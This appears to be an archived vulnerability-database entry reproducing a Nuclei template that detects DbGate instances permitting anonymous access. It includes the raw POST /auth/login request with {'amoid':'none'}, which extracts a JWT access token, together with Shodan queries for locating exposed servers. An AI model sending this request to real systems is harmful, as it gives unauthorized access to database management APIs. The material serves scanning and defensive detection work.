---
title: 'dbgate-anonymous-access: DbGate Anonymous Access - Detection'
cve: ''
severity: 高危
type: ''
vendor: dbgate
product: DbGate Anonymous Access
published: '2026-04-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dbgate-anonymous-access.yaml
biupoc_url: https://poc.biu.life/ti/3PGTQiP_nLIkuUjmjcjy0GpKAsHqR0_t8Dv4iaU2o9l2G-yL3DRBCy0bzD4ORkluLBIzNpe8WYTN9NnYA_fmSBI54wEqPEAE6g
references:
- https://github.com/projectdiscovery/nuclei-templates/pull/15892
- https://s4e.io/tools/dbgate-anonymous-access-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/24351235184
- https://cve.imfht.com/poc_detail/330c035c216ba18e8aa0d9844c54a9f1770d3774
- https://s4e.io/tools/dbgate-web-client-unauth-rce-vulnerability-detection-scanner
- https://docs.dbgate.io/admin/roles/index.html
- https://docs.dbgate.io/admin/permissions/
- https://github.com/dbgate/dbgate/security
---

# dbgate-anonymous-access: DbGate Anonymous Access - Detection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3PGTQiP_nLIkuUjmjcjy0GpKAsHqR0_t8Dv4iaU2o9l2G-yL3DRBCy0bzD4ORkluLBIzNpe8WYTN9NnYA_fmSBI54wEqPEAE6g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DbGate Anonymous Access
- **收录日期**：2026-04-16
- **PoC 状态**：Public

## 描述

Detected DbGate instances that allowed anonymous access due to insecure default authentication settings, where unauthenticated users could obtain a valid JWT token and access database management APIs.

## PoC

```yaml
id: dbgate-anonymous-access

info:
  name: DbGate Anonymous Access - Detection
  author: benharvey-sage
  severity: high
  description: |
    Detected DbGate instances that allowed anonymous access due to insecure default authentication settings, where unauthenticated users could obtain a valid JWT token and access database management APIs.
  reference:
    - https://github.com/dbgate/dbgate
    - https://dbgate.io/
    - https://docs.dbgate.io/
  classification:
    cwe-id: CWE-1188
  metadata:
    verified: true
    max-request: 1
    vendor: dbgate
    product: dbgate
    shodan-query:
      - http.title:"DbGate"
      - http.favicon.hash:-1320884137,1198579728,361029891,-1421367029,1377130137,-1258062033
  tags: misconfig,exposure,unauth,anonymous,dbgate

http:
  - raw:
      - |
        POST /auth/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"amoid":"none"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{"accessToken":"'

      - type: status
        status:
          - 200

    extractors:
      - type: json
        name: access_token
        part: body
        json:
          - '.accessToken'
# digest: 4a0a0047304502204c7707c5997ffe2cb5f347e9ba1168a25041b71ee35449a46935ee80af2e6ddf022100b536626f8b400173b9cee5cf706efe8b63f5be1608893af8cbf28037d8fb061f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_dbgate-anonymous-access-dbgate-anonymous-access-detection.yaml`](../../pocs/2026/2026_dbgate-anonymous-access-dbgate-anonymous-access-detection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dbgate-anonymous-access.yaml
- https://github.com/projectdiscovery/nuclei-templates/pull/15892
- https://s4e.io/tools/dbgate-anonymous-access-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/24351235184
- https://cve.imfht.com/poc_detail/330c035c216ba18e8aa0d9844c54a9f1770d3774
- https://s4e.io/tools/dbgate-web-client-unauth-rce-vulnerability-detection-scanner
- https://docs.dbgate.io/admin/roles/index.html
- https://docs.dbgate.io/admin/permissions/
- https://github.com/dbgate/dbgate/security
